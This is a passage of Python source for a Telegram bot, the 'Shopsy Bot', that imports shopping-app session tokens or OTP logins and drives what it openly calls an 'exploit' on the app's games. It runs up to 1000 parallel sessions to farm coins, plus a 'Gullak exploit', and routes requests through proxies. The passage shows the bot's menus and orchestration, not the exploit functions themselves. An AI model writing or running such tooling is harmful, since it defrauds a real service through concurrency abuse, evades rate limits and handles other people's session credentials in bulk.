    def __init__(self, token: str):
        self.token = token
        self.app = None
        self.running_tasks = {}
        self.delete_sessions = {}  # user_id -> {client, flow_id}
    
    def build_app(self):
        self.app = Application.builder().token(self.token).build()
        self._setup_handlers()
        return self.app
    
    def _setup_handlers(self):
        # Login conversation handler
        login_conv_handler = ConversationHandler(
            entry_points=[
                CallbackQueryHandler(self.login_otp_start, pattern="^login_otp$"),
                CallbackQueryHandler(self.login_json_start, pattern="^login_json$"),
            ],
            states={
                OTP_PHONE: [MessageHandler(filters.TEXT & ~filters.COMMAND, self.otp_phone)],
                OTP_VERIFY: [MessageHandler(filters.TEXT & ~filters.COMMAND, self.otp_verify)],
                JSON_PASTE: [
                    MessageHandler(filters.TEXT & ~filters.COMMAND, self.json_paste),
                    MessageHandler(filters.Document.ALL, self.json_file),
                ],
            },
            fallbacks=[
                CommandHandler("cancel", self.cancel),
                CallbackQueryHandler(self.cancel_callback, pattern="^cancel$"),
            ],
            allow_reentry=True,
        )
        self.app.add_handler(login_conv_handler)
        
        # Delete conversation handler
        delete_conv_handler = ConversationHandler(
            entry_points=[
                CallbackQueryHandler(self.delete_menu, pattern="^delete_menu$"),
            ],
            states={
                DELETE_MENU: [
                    CallbackQueryHandler(self.delete_account_select, pattern="^del_acc_"),
                ],
                DELETE_CONFIRM: [
                    CallbackQueryHandler(self.delete_confirm, pattern="^(del_yes|del_no)$"),
                ],
                DELETE_OTP: [
                    MessageHandler(filters.TEXT & ~filters.COMMAND, self.delete_otp),
                ],
            },
            fallbacks=[
                CommandHandler("cancel", self.cancel),
                CallbackQueryHandler(self.cancel_callback, pattern="^cancel$"),
            ],
            allow_reentry=True,
        )
        self.app.add_handler(delete_conv_handler)
        
        # Concurrency conversation handler
        concurrency_conv_handler = ConversationHandler(
            entry_points=[
                CallbackQueryHandler(self.play_concurrency_input, pattern="^concurrency_"),
            ],
            states={
                PLAY_CONCURRENCY: [MessageHandler(filters.TEXT & ~filters.COMMAND, self.play_concurrency)],
            },
            fallbacks=[
                CommandHandler("cancel", self.cancel),
                CallbackQueryHandler(self.cancel_callback, pattern="^cancel$"),
            ],
            allow_reentry=True,
        )
        self.app.add_handler(concurrency_conv_handler)
        
        # Command handlers
        self.app.add_handler(CommandHandler("start", self.start))
        self.app.add_handler(CommandHandler("grant", self.grant_command))
        self.app.add_handler(CommandHandler("revoke", self.revoke_command))
        self.app.add_handler(CommandHandler("stop", self.stop_command))
        
        # Callback handlers
        self.app.add_handler(CallbackQueryHandler(self.login_menu, pattern="^login_menu$"))
        self.app.add_handler(CallbackQueryHandler(self.main_menu, pattern="^main_menu$"))
        self.app.add_handler(CallbackQueryHandler(self.accounts_menu, pattern="^accounts_menu$"))
        self.app.add_handler(CallbackQueryHandler(self.account_action, pattern="^(acc_|remove_|export_)"))
        self.app.add_handler(CallbackQueryHandler(self.play_menu, pattern="^play_menu$"))
        self.app.add_handler(CallbackQueryHandler(self.play_game_select, pattern="^game_"))
        self.app.add_handler(CallbackQueryHandler(self.play_account_select, pattern="^play_acc_"))
    
    # ============================================================
    # COMMAND HANDLERS
    # ============================================================
    
    async def start(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user_id = update.effective_user.id
        if not is_allowed(user_id):
            await update.message.reply_text("❌ You are not authorised to use this bot.")
            return
        await self.show_main_menu(update, context)
    
    async def show_main_menu(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        menu_text = (
            "🏠 *Shopsy Bot - Main Menu*\n\n"
            "⚡ Parallel exploit with 200+ concurrent games!\n"
            "🔹 Supports OTP and JSON login\n"
            "🗑️ Account deletion available"
        )
        keyboard = [
            [InlineKeyboardButton("🔑 Login", callback_data="login_menu")],
            [InlineKeyboardButton("📂 My Accounts", callback_data="accounts_menu")],
            [InlineKeyboardButton("🎮 Play Games", callback_data="play_menu")],
            [InlineKeyboardButton("🗑️ Delete Account", callback_data="delete_menu")],
        ]
        if update.callback_query:
            await update.callback_query.edit_message_text(
                menu_text, parse_mode=ParseMode.MARKDOWN, reply_markup=InlineKeyboardMarkup(keyboard)
            )
        else:
            await update.message.reply_text(
                menu_text, parse_mode=ParseMode.MARKDOWN, reply_markup=InlineKeyboardMarkup(keyboard)
            )
    
    async def main_menu(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        await self.show_main_menu(update, context)
    
    # ============================================================
    # LOGIN
    # ============================================================
    
    async def login_menu(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        query = update.callback_query
        await query.answer()
        context.user_data.clear()
        
        keyboard = [
            [InlineKeyboardButton("📱 OTP Login (Mobile)", callback_data="login_otp")],
            [InlineKeyboardButton("📄 JSON Login (Import)", callback_data="login_json")],
            [InlineKeyboardButton("🔙 Back", callback_data="main_menu")],
        ]
        await query.edit_message_text(
            "🔑 *Login Options*\n\nChoose your login method:",
            parse_mode=ParseMode.MARKDOWN,
            reply_markup=InlineKeyboardMarkup(keyboard)
        )
    
    # ============================================================
    # OTP LOGIN
    # ============================================================
    
    async def login_otp_start(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        query = update.callback_query
        await query.answer()
        context.user_data.clear()
        await query.edit_message_text(
            "📱 *OTP Login*\n\nPlease send your 10-digit mobile number.\nExample: `9876543210`",
            parse_mode=ParseMode.MARKDOWN,
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Cancel", callback_data="login_menu")]]),
        )
        return OTP_PHONE
    
    async def otp_phone(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        phone = update.message.text.strip()
        if not phone.isdigit() or len(phone) != 10:
            await update.message.reply_text("❌ Invalid number. Please send 10 digits.")
            return OTP_PHONE
        
        context.user_data["phone"] = phone
        await update.message.reply_text("⏳ Sending OTP... Please wait.")
        
        try:
            async with AsyncShopsyClient(fast=True) as client:
                await client.bootstrap()
                request_id = await client.send_otp(phone)
                context.user_data["client_state"] = {
                    "device_id": client.ctx.device_id,
                    "visit_id": client.ctx.visit_id,
                    "dc_id": client.ctx.dc_id,
                    "request_id": request_id,
                }
                
                await update.message.reply_text(
                    "✅ OTP sent! Please enter the 6-digit OTP.",
                    reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Cancel", callback_data="login_menu")]]),
                )
                return OTP_VERIFY
        except Exception as e:
            await update.message.reply_text(f"❌ Failed to send OTP: {str(e)}")
            return ConversationHandler.END
    
    async def otp_verify(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        otp = update.message.text.strip()
        if not otp.isdigit() or len(otp) != 6:
            await update.message.reply_text("❌ Invalid OTP. Please send 6 digits.")
            return OTP_VERIFY
        
        phone = context.user_data.get("phone")
        client_state = context.user_data.get("client_state", {})
        request_id = client_state.get("request_id")
        
        if not phone or not request_id:
            await update.message.reply_text("❌ Session expired. Please start over.")
            return ConversationHandler.END
        
        await update.message.reply_text("⏳ Verifying OTP...")
        
        try:
            async with AsyncShopsyClient(fast=True) as client:
                client.ctx.device_id = client_state.get("device_id", uuid.uuid4().hex)
                client.ctx.visit_id = client_state.get("visit_id", f"{uuid.uuid4().hex}-{int(time.time() * 1000)}")
                client.ctx.dc_id = client_state.get("dc_id", "1")
                client._sync_urls()
                
                await client.verify_otp(phone, otp, request_id)
                
                user_id = update.effective_user.id
                tokens = client.export_session()
                tokens["phone"] = phone
                account_name = generate_account_name(user_id)
                save_account(user_id, account_name, tokens)
                
                await update.message.reply_text(
                    f"✅ Login successful!\n"
                    f"📱 Account: `{account_name}`\n"
                    f"👤 Name: {client.ctx.user_name or 'User'}\n"
                    f"🆔 Account ID: {client.ctx.account_id}",
                    parse_mode=ParseMode.MARKDOWN,
                    reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Main Menu", callback_data="main_menu")]]),
                )
                context.user_data.clear()
                return ConversationHandler.END
        except Exception as e:
            await update.message.reply_text(f"❌ Verification failed: {str(e)}")
            return OTP_VERIFY
    
    # ============================================================
    # JSON LOGIN
    # ============================================================
    
    async def login_json_start(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        query = update.callback_query
        await query.answer()
        context.user_data.clear()
        await query.edit_message_text(
            "📄 *JSON Login*\n\n"
            "Paste your session JSON or upload a `.json` file.\n\n"
            "Required fields: `at`, `sn`, `accountId`\n"
            "Optional: `secureToken`, `secureCookie`, `ud`, `vd`",
            parse_mode=ParseMode.MARKDOWN,
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Cancel", callback_data="login_menu")]]),
        )
        return JSON_PASTE
    
    async def json_paste(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user_id = update.effective_user.id
        text = update.message.text.strip()
        
        try:
            tokens = json.loads(text)
        except json.JSONDecodeError as e:
            await update.message.reply_text(f"❌ Invalid JSON: {str(e)}")
            return JSON_PASTE
        
        if not isinstance(tokens, dict):
            await update.message.reply_text("❌ JSON must be a dictionary/object.")
            return JSON_PASTE
        
        if not tokens.get('at') or not tokens.get('sn'):
            await update.message.reply_text("❌ Missing required fields: `at` and `sn` are required.")
            return JSON_PASTE
        
        await update.message.reply_text("⏳ Validating session...")
        
        try:
            async with AsyncShopsyClient(fast=True) as client:
                if client.import_session(tokens):
                    try:
                        user = await client.get_user(refresh=True)
                        client.ctx.user_name = user.get('basic', {}).get('userName', 'User')
                    except Exception:
                        pass
                    
                    export_tokens = client.export_session()
                    for key in ['phone', 'email']:
                        if key in tokens:
                            export_tokens[key] = tokens[key]
                    
                    account_name = generate_account_name(user_id)
                    save_account(user_id, account_name, export_tokens)
                    
                    await update.message.reply_text(
                        f"✅ Session imported successfully!\n"
                        f"📁 Account: `{account_name}`\n"
                        f"👤 Name: {client.ctx.user_name or 'User'}\n"
                        f"🆔 Account ID: {client.ctx.account_id}",
                        parse_mode=ParseMode.MARKDOWN,
                        reply_markup=InlineKeyboardMarkup([
                            [InlineKeyboardButton("🔙 Main Menu", callback_data="main_menu")],
                            [InlineKeyboardButton("🗑️ Delete Account", callback_data="delete_menu")],
                        ]),
                    )
                    context.user_data.clear()
                    return ConversationHandler.END
                else:
                    await update.message.reply_text("❌ Failed to import session.")
                    return JSON_PASTE
        except Exception as e:
            await update.message.reply_text(f"❌ Import failed: {str(e)}")
            return JSON_PASTE
    
    async def json_file(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user_id = update.effective_user.id
        doc = update.message.document
        
        if not doc or not doc.file_name.endswith(".json"):
            await update.message.reply_text("❌ Please send a `.json` file.")
            return JSON_PASTE
        
        await update.message.reply_text("⏳ Downloading and parsing file...")
        
        try:
            file = await doc.get_file()
            content = await file.download_as_bytearray()
            tokens = json.loads(content)
        except Exception as e:
            await update.message.reply_text(f"❌ Failed to read file: {str(e)}")
            return JSON_PASTE
        
        if not isinstance(tokens, dict):
            await update.message.reply_text("❌ JSON must be a dictionary/object.")
            return JSON_PASTE
        
        if not tokens.get('at') or not tokens.get('sn'):
            await update.message.reply_text("❌ Missing required fields: `at` and `sn` are required.")
            return JSON_PASTE
        
        try:
            async with AsyncShopsyClient(fast=True) as client:
                if client.import_session(tokens):
                    try:
                        user = await client.get_user(refresh=True)
                        client.ctx.user_name = user.get('basic', {}).get('userName', 'User')
                    except Exception:
                        pass
                    
                    export_tokens = client.export_session()
                    for key in ['phone', 'email']:
                        if key in tokens:
                            export_tokens[key] = tokens[key]
                    
                    account_name = generate_account_name(user_id)
                    save_account(user_id, account_name, export_tokens)
                    
                    await update.message.reply_text(
                        f"✅ Session imported successfully!\n"
                        f"📁 Account: `{account_name}`\n"
                        f"👤 Name: {client.ctx.user_name or 'User'}\n"
                        f"🆔 Account ID: {client.ctx.account_id}",
                        parse_mode=ParseMode.MARKDOWN,
                        reply_markup=InlineKeyboardMarkup([
                            [InlineKeyboardButton("🔙 Main Menu", callback_data="main_menu")],
                            [InlineKeyboardButton("🗑️ Delete Account", callback_data="delete_menu")],
                        ]),
                    )
                    context.user_data.clear()
                    return ConversationHandler.END
                else:
                    await update.message.reply_text("❌ Failed to import session.")
                    return JSON_PASTE
        except Exception as e:
            await update.message.reply_text(f"❌ Import failed: {str(e)}")
            return JSON_PASTE
    
    # ============================================================
    # ACCOUNTS
    # ============================================================
    
    async def accounts_menu(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        query = update.callback_query
        await query.answer()
        user_id = update.effective_user.id
        accounts = get_account_names(user_id)
        
        if not accounts:
            await query.edit_message_text(
                "📭 No saved accounts.\n\nLogin first using OTP or JSON import.",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Back", callback_data="main_menu")]]),
            )
            return
        
        keyboard = []
        for name in accounts:
            keyboard.append([InlineKeyboardButton(f"📱 {name}", callback_data=f"acc_{name}")])
        keyboard.append([InlineKeyboardButton("🔙 Back", callback_data="main_menu")])
        
        await query.edit_message_text(
            "📂 *Your Accounts*", parse_mode=ParseMode.MARKDOWN, reply_markup=InlineKeyboardMarkup(keyboard)
        )
    
    async def account_action(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        query = update.callback_query
        await query.answer()
        data = query.data
        user_id = update.effective_user.id
        
        if data.startswith("acc_"):
            account_name = data[4:]
            context.user_data["selected_account"] = account_name
            tokens = load_account(user_id, account_name)
            
            info_text = (
                f"📱 *Account: {account_name}*\n\n"
                f"🆔 Account ID: `{tokens.get('accountId', 'N/A')}`\n"
                f"👤 Name: {tokens.get('userName', 'User')}\n"
                f"📱 Phone: {tokens.get('phone', 'N/A')}\n"
                f"📧 Email: {tokens.get('email', 'N/A')}"
            )
            
            keyboard = [
                [InlineKeyboardButton("🎮 Play Game", callback_data=f"play_acc_{account_name}")],
                [InlineKeyboardButton("🗑️ Delete Account", callback_data=f"del_acc_{account_name}")],
                [InlineKeyboardButton("📤 Export JSON", callback_data=f"export_{account_name}")],
                [InlineKeyboardButton("❌ Remove", callback_data=f"remove_{account_name}")],
                [InlineKeyboardButton("🔙 Back", callback_data="accounts_menu")],
            ]
            await query.edit_message_text(
                info_text, parse_mode=ParseMode.MARKDOWN, reply_markup=InlineKeyboardMarkup(keyboard)
            )
        
        elif data.startswith("remove_"):
            account_name = data[7:]
            delete_account(user_id, account_name)
            await query.answer("Account removed.")
            await self.accounts_menu(update, context)
        
        elif data.startswith("export_"):
            account_name = data[7:]
            tokens = load_account(user_id, account_name)
            if tokens:
                json_text = json.dumps(tokens, indent=2, ensure_ascii=False)
                if len(json_text) > 4000:
                    file_path = DATA_DIR / f"{account_name}_export.json"
                    with open(file_path, "w") as f:
                        f.write(json_text)
                    await query.message.reply_document(
                        document=open(file_path, "rb"),
                        filename=f"{account_name}_export.json",
                        caption=f"📤 Export of account: {account_name}"
                    )
                    file_path.unlink()
                else:
                    await query.edit_message_text(
                        f"📤 *Account: {account_name}*\n\n```json\n{json_text}\n```",
                        parse_mode=ParseMode.MARKDOWN,
                        reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Back", callback_data=f"acc_{account_name}")]]),
                    )
            else:
                await query.answer("Account not found.")
    
    # ============================================================
    # PLAY GAMES
    # ============================================================
    
    async def play_menu(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        query = update.callback_query
        await query.answer()
        user_id = update.effective_user.id
        accounts = get_account_names(user_id)
        
        if not accounts:
            await query.edit_message_text(
                "📭 No saved accounts. Please login first.",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Back", callback_data="main_menu")]]),
            )
            return
        
        keyboard = []
        for name in accounts:
            keyboard.append([InlineKeyboardButton(f"📱 {name}", callback_data=f"play_acc_{name}")])
        keyboard.append([InlineKeyboardButton("🔙 Back", callback_data="main_menu")])
        
        await query.edit_message_text(
            "🎮 *Select Account to Play*", parse_mode=ParseMode.MARKDOWN, reply_markup=InlineKeyboardMarkup(keyboard)
        )
    
    async def play_account_select(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        query = update.callback_query
        await query.answer()
        data = query.data
        
        if data.startswith("play_acc_"):
            account_name = data[9:]
            context.user_data["selected_account"] = account_name
            
            keyboard = []
            for i, game in enumerate(GAMES, 1):
                keyboard.append([InlineKeyboardButton(f"{i}. {game['name']}", callback_data=f"game_{game['id']}")])
            keyboard.append([InlineKeyboardButton("🔄 All Games", callback_data="game_all")])
            keyboard.append([InlineKeyboardButton("🔙 Back", callback_data="play_menu")])
            
            await query.edit_message_text(
                "🎮 *Select a Game*\n\nChoose which game to exploit:",
                parse_mode=ParseMode.MARKDOWN,
                reply_markup=InlineKeyboardMarkup(keyboard)
            )
    
    async def play_game_select(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        query = update.callback_query
        await query.answer()
        data = query.data
        
        if data.startswith("game_"):
            if data == "game_all":
                context.user_data["game_choice"] = "all"
                context.user_data["game_id"] = None
            else:
                game_id = data[5:]
                context.user_data["game_choice"] = "single"
                context.user_data["game_id"] = game_id
            
            await self.show_concurrency_options(update, context)
    
    async def show_concurrency_options(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        keyboard = [
            [InlineKeyboardButton("🔥 50 (Default)", callback_data="concurrency_50")],
            [InlineKeyboardButton("⚡ 100", callback_data="concurrency_100")],
            [InlineKeyboardButton("💀 200", callback_data="concurrency_200")],
            [InlineKeyboardButton("☠️ 500", callback_data="concurrency_500")],
            [InlineKeyboardButton("🎯 Custom", callback_data="concurrency_custom")],
            [InlineKeyboardButton("🔙 Back", callback_data="play_menu")],
        ]
        
        text = (
            "⚙️ *Select Concurrency Level*\n\n"
            "How many parallel sessions to run?\n\n"
            "• 50: Safe & recommended\n"
            "• 100: Aggressive\n"
            "• 200+: Extreme (may get rate-limited)\n\n"
            "⚠️ Higher numbers = more coins but higher risk"
        )
        
        if update.callback_query:
            await update.callback_query.edit_message_text(
                text, parse_mode=ParseMode.MARKDOWN, reply_markup=InlineKeyboardMarkup(keyboard)
            )
        else:
            await update.message.reply_text(
                text, parse_mode=ParseMode.MARKDOWN, reply_markup=InlineKeyboardMarkup(keyboard)
            )
    
    async def play_concurrency_input(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        query = update.callback_query
        await query.answer()
        data = query.data
        
        if data == "concurrency_custom":
            await query.edit_message_text(
                "✏️ Enter custom concurrency number (10-1000):",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Cancel", callback_data="play_menu")]]),
            )
            return PLAY_CONCURRENCY
        
        try:
            concurrency = int(data.replace("concurrency_", ""))
            context.user_data["concurrency"] = concurrency
            await self.start_game_run(update, context)
            return ConversationHandler.END
        except ValueError:
            await query.edit_message_text("❌ Invalid concurrency value.")
            return PLAY_CONCURRENCY
    
    async def play_concurrency(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        try:
            concurrency = int(update.message.text.strip())
            if concurrency < 10 or concurrency > 1000:
                await update.message.reply_text("❌ Please enter a number between 10 and 1000.")
                return PLAY_CONCURRENCY
        except ValueError:
            await update.message.reply_text("❌ Please enter a valid number.")
            return PLAY_CONCURRENCY
        
        context.user_data["concurrency"] = concurrency
        await self.start_game_run(update, context)
        return ConversationHandler.END
    
    async def start_game_run(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user_id = update.effective_user.id
        account_name = context.user_data.get("selected_account")
        game_choice = context.user_data.get("game_choice", "single")
        game_id = context.user_data.get("game_id")
        concurrency = context.user_data.get("concurrency", DEFAULT_PARALLEL)
        
        if not account_name:
            if update.callback_query:
                await update.callback_query.edit_message_text("❌ No account selected.")
            else:
                await update.message.reply_text("❌ No account selected.")
            return
        
        tokens = load_account(user_id, account_name)
        if not tokens:
            if update.callback_query:
                await update.callback_query.edit_message_text("❌ Account not found.")
            else:
                await update.message.reply_text("❌ Account not found.")
            return
        
        game_name = "All Games" if game_choice == "all" else next((g["name"] for g in GAMES if g["id"] == game_id), game_id)
        
        if update.callback_query:
            await update.callback_query.edit_message_text(
                f"🎮 *Starting Game Run*\n\n"
                f"📱 Account: `{account_name}`\n"
                f"🎯 Game: {game_name}\n"
                f"⚡ Concurrency: {concurrency}\n\n"
                f"⏳ Running... This will take a few minutes.",
                parse_mode=ParseMode.MARKDOWN
            )
            message = update.callback_query.message
        else:
            message = await update.message.reply_text(
                f"🎮 *Starting Game Run*\n\n"
                f"📱 Account: `{account_name}`\n"
                f"🎯 Game: {game_name}\n"
                f"⚡ Concurrency: {concurrency}\n\n"
                f"⏳ Running...",
                parse_mode=ParseMode.MARKDOWN
            )
        
        progress_messages = []
        
        def progress_callback(msg):
            progress_messages.append(msg)
            if len(progress_messages) % 5 == 0 or any(k in msg for k in ["✅", "❌", "💰", "Total"]):
                asyncio.create_task(self.update_progress(message, progress_messages[-10:], account_name))
        
        try:
            async with AsyncShopsyClient(fast=True) as client:
                if not client.import_session(tokens):
                    await self.update_progress(message, ["❌ Failed to import session"], account_name, final=True)
                    return
                
                try:
                    user = await client.get_user(refresh=True)
                    client.ctx.user_name = user.get('basic', {}).get('userName', 'User')
                    progress_callback(f"✅ Session verified: {client.ctx.user_name}")
                except Exception as e:
                    progress_callback(f"⚠️ Could not verify session: {e}")
                
                total_coins = 0
                all_logs = []
                
                if game_choice == "single":
                    coins, logs = await run_single_game(client, game_id, concurrency, 0.0, 0.0, progress_callback)
                    total_coins += coins
                    all_logs.extend(logs)
                else:
                    parallel_configs = {game["id"]: concurrency for game in GAMES}
                    coins, logs = await run_all_games(client, parallel_configs, 0.0, 0.0, progress_callback)
                    total_coins += coins
                    all_logs.extend(logs)
                
                progress_callback("💰 Running Gullak exploit...")
                gullak_coins, gullak_logs = await parallel_gullak_exploit(client, 10, progress_callback)
                total_coins += gullak_coins
                all_logs.extend(gullak_logs)
                
                summary = client.print_summary()
                progress_callback(summary)
                progress_callback(f"💰 Total extra coins earned: {total_coins}")
                
                final_logs = all_logs[-15:] if len(all_logs) > 15 else all_logs
                await self.update_progress(
                    message,
                    [
                        "✅ *GAME RUN COMPLETE!*",
                        f"📱 Account: `{account_name}`",
                        f"💰 Total coins earned: **{total_coins}**",
                        f"👤 Name: {client.ctx.user_name or 'User'}",
                        "",
                        "📋 *Recent progress:*"
                    ] + final_logs,
                    account_name,
                    final=True
                )
                
        except Exception as e:
            await self.update_progress(message, [f"❌ Error: {str(e)}"], account_name, final=True)
        
        context.user_data.clear()
    
    async def update_progress(self, message, messages: List[str], account_name: str, final: bool = False):
        try:
            text = f"🎮 *Game Run: {account_name}*\n\n"
            if final:
                text += "✅ *COMPLETED*\n\n"
            
            display_msgs = messages[-15:] if len(messages) > 15 else messages
            text += "\n".join(display_msgs)
            
            if len(text) > 4000:
                text = text[:4000] + "\n... (truncated)"
            
            await message.edit_text(text[:4096], parse_mode=ParseMode.MARKDOWN)
        except Exception as e:
            print(f"Failed to update progress: {e}")
    
    # ============================================================
    # DELETE ACCOUNT
    # ============================================================
    
    async def delete_menu(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Show delete menu with list of accounts"""
        query = update.callback_query
        await query.answer()
        user_id = update.effective_user.id
        accounts = get_account_names(user_id)
        
        if not accounts:
            await query.edit_message_text(
                "📭 No saved accounts to delete.\n\nLogin first using OTP or JSON import.",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Back", callback_data="main_menu")]]),
            )
            return
        
        keyboard = []
        for name in accounts:
            keyboard.append([InlineKeyboardButton(f"🗑️ {name}", callback_data=f"del_acc_{name}")])
        keyboard.append([InlineKeyboardButton("🔙 Back", callback_data="main_menu")])
        
        await query.edit_message_text(
            "🗑️ *Select Account to Delete*\n\n"
            "⚠️ This action is **IRREVERSIBLE**!\n"
            "All your data will be permanently deleted.",
            parse_mode=ParseMode.MARKDOWN,
            reply_markup=InlineKeyboardMarkup(keyboard)
        )
        return DELETE_MENU
    
    async def delete_account_select(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle account selection for deletion"""
        query = update.callback_query
        await query.answer()
        data = query.data
        
        if data.startswith("del_acc_"):
            account_name = data[8:]
            user_id = update.effective_user.id
            context.user_data["delete_account_name"] = account_name
            
            # Load account tokens
            tokens = load_account(user_id, account_name)
            if not tokens:
                await query.edit_message_text(
                    "❌ Account not found.",
                    reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Back", callback_data="delete_menu")]]),
                )
                return DELETE_MENU
            
            # Initialize delete client with FRESH device_id
            proxy = get_working_proxy()
            client = ShopsyDeleteClient(proxy=proxy)
            
            if not client.import_session(tokens):
                await query.edit_message_text(
                    "❌ Failed to import session for deletion. Token may be invalid.",
                    reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Back", callback_data="delete_menu")]]),
                )
                return DELETE_MENU
            
            # Store client
            self.delete_sessions[user_id] = {
                'client': client,
                'account_name': account_name,
                'flow_id': None
            }
            
            # Show confirmation
            confirm_text = (
                f"⚠️ *WARNING: Account Deletion*\n\n"
                f"Account: `{account_name}`\n"
                f"🆔 ID: `{client.account_id}`\n"
                f"👤 Name: {client.user_name}\n\n"
                f"This action is **IRREVERSIBLE**!\n"
                f"All your data will be permanently deleted.\n\n"
                f"Are you sure you want to continue?"
            )
            
            await query.edit_message_text(
                confirm_text,
                parse_mode=ParseMode.MARKDOWN,
                reply_markup=InlineKeyboardMarkup([
                    [InlineKeyboardButton("✅ YES, DELETE", callback_data="del_yes")],
                    [InlineKeyboardButton("❌ NO, CANCEL", callback_data="del_no")],
                ]),
            )
            return DELETE_CONFIRM
        
        return DELETE_MENU
    
    async def delete_confirm(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle delete confirmation"""
        query = update.callback_query
        await query.answer()
        user_id = update.effective_user.id
        
        if query.data == "del_no":
            await query.edit_message_text(
                "✅ Deletion cancelled.",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Back", callback_data="main_menu")]]),
            )
            return ConversationHandler.END
        
        # User confirmed deletion
        session_data = self.delete_sessions.get(user_id)
        if not session_data:
            await query.edit_message_text(
                "❌ Session expired. Please start over.",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Back", callback_data="delete_menu")]]),
            )
            return ConversationHandler.END
        
        client = session_data['client']
        account_name = session_data['account_name']
        
        # Step 1: Verify account delete page
        await query.edit_message_text("⏳ Verifying account delete page...")
        
        try:
            if not client.verify_account_delete():
                await query.edit_message_text(
                    "❌ Account verification failed. Session may be expired.\n\n"
                    "Try logging in again with fresh session JSON.",
                    reply_markup=InlineKeyboardMarkup([
                        [InlineKeyboardButton("🔑 Re-login", callback_data="login_menu")],
                        [InlineKeyboardButton("🔙 Back", callback_data="main_menu")],
                    ]),
                )
                return ConversationHandler.END
        except Exception as e:
            await query.edit_message_text(
                f"❌ Error during verification: {str(e)}",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Back", callback_data="main_menu")]]),
            )
            return ConversationHandler.END
        
        # Step 2: Request OTP
        await query.edit_message_text("⏳ Requesting OTP for account deletion...")
        
        try:
            flow_instance_id = client.request_delete_otp()
            if not flow_instance_id:
                await query.edit_message_text(
                    "❌ Failed to request OTP. Please try again.",
                    reply_markup=InlineKeyboardMarkup([
                        [InlineKeyboardButton("🔄 Retry", callback_data="delete_menu")],
                        [InlineKeyboardButton("🔙 Back", callback_data="main_menu")],
                    ]),
                )
                return ConversationHandler.END
        except Exception as e:
            await query.edit_message_text(
                f"❌ Error requesting OTP: {str(e)}",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Back", callback_data="main_menu")]]),
            )
            return ConversationHandler.END
        
        # Store flow instance ID
        session_data['flow_id'] = flow_instance_id
        
        await query.edit_message_text(
            f"✅ OTP sent to your registered phone/email!\n\n"
            f"📱 Account: `{account_name}`\n"
            f"🆔 ID: `{client.account_id}`\n"
            f"📝 Flow ID: `{flow_instance_id[:20]}...`\n\n"
            f"Please enter the 6-digit OTP you received:",
            parse_mode=ParseMode.MARKDOWN,
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Cancel", callback_data="main_menu")]]),
        )
        return DELETE_OTP
    
    async def delete_otp(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle OTP entry"""
        user_id = update.effective_user.id
        otp = update.message.text.strip()
        
        if not otp.isdigit() or len(otp) != 6:
            await update.message.reply_text("❌ Invalid OTP. Please send 6 digits.")
            return DELETE_OTP
        
        session_data = self.delete_sessions.get(user_id)
        if not session_data:
            await update.message.reply_text(
                "❌ Session expired. Please start over.",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Back", callback_data="delete_menu")]]),
            )
            return ConversationHandler.END
        
        client = session_data['client']
        account_name = session_data['account_name']
        flow_instance_id = session_data.get('flow_id')
        
        if not flow_instance_id:
            await update.message.reply_text(
                "❌ No active flow. Please start over.",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("🔄 Retry", callback_data="delete_menu")]]),
            )
            return ConversationHandler.END
        
        await update.message.reply_text("⏳ Verifying OTP and deleting account...")
        
        try:
            if client.verify_delete_otp(flow_instance_id, otp):
                # Delete the account file
                delete_account(user_id, account_name)
                
                # Clean up session
                if user_id in self.delete_sessions:
                    del self.delete_sessions[user_id]
                
                await update.message.reply_text(
                    f"✅ **ACCOUNT DELETED SUCCESSFULLY!**\n\n"
                    f"Account: `{account_name}`\n"
                    f"🆔 ID: `{client.account_id}`\n"
                    f"Name: {client.user_name}\n\n"
                    f"This account has been permanently deleted.",
                    parse_mode=ParseMode.MARKDOWN,
                    reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("🔙 Main Menu", callback_data="main_menu")]]),
                )
                return ConversationHandler.END
            else:
                await update.message.reply_text(
                    "❌ OTP verification failed. Please try again.",
                    reply_markup=InlineKeyboardMarkup([
                        [InlineKeyboardButton("🔄 Retry OTP", callback_data="delete_menu")],
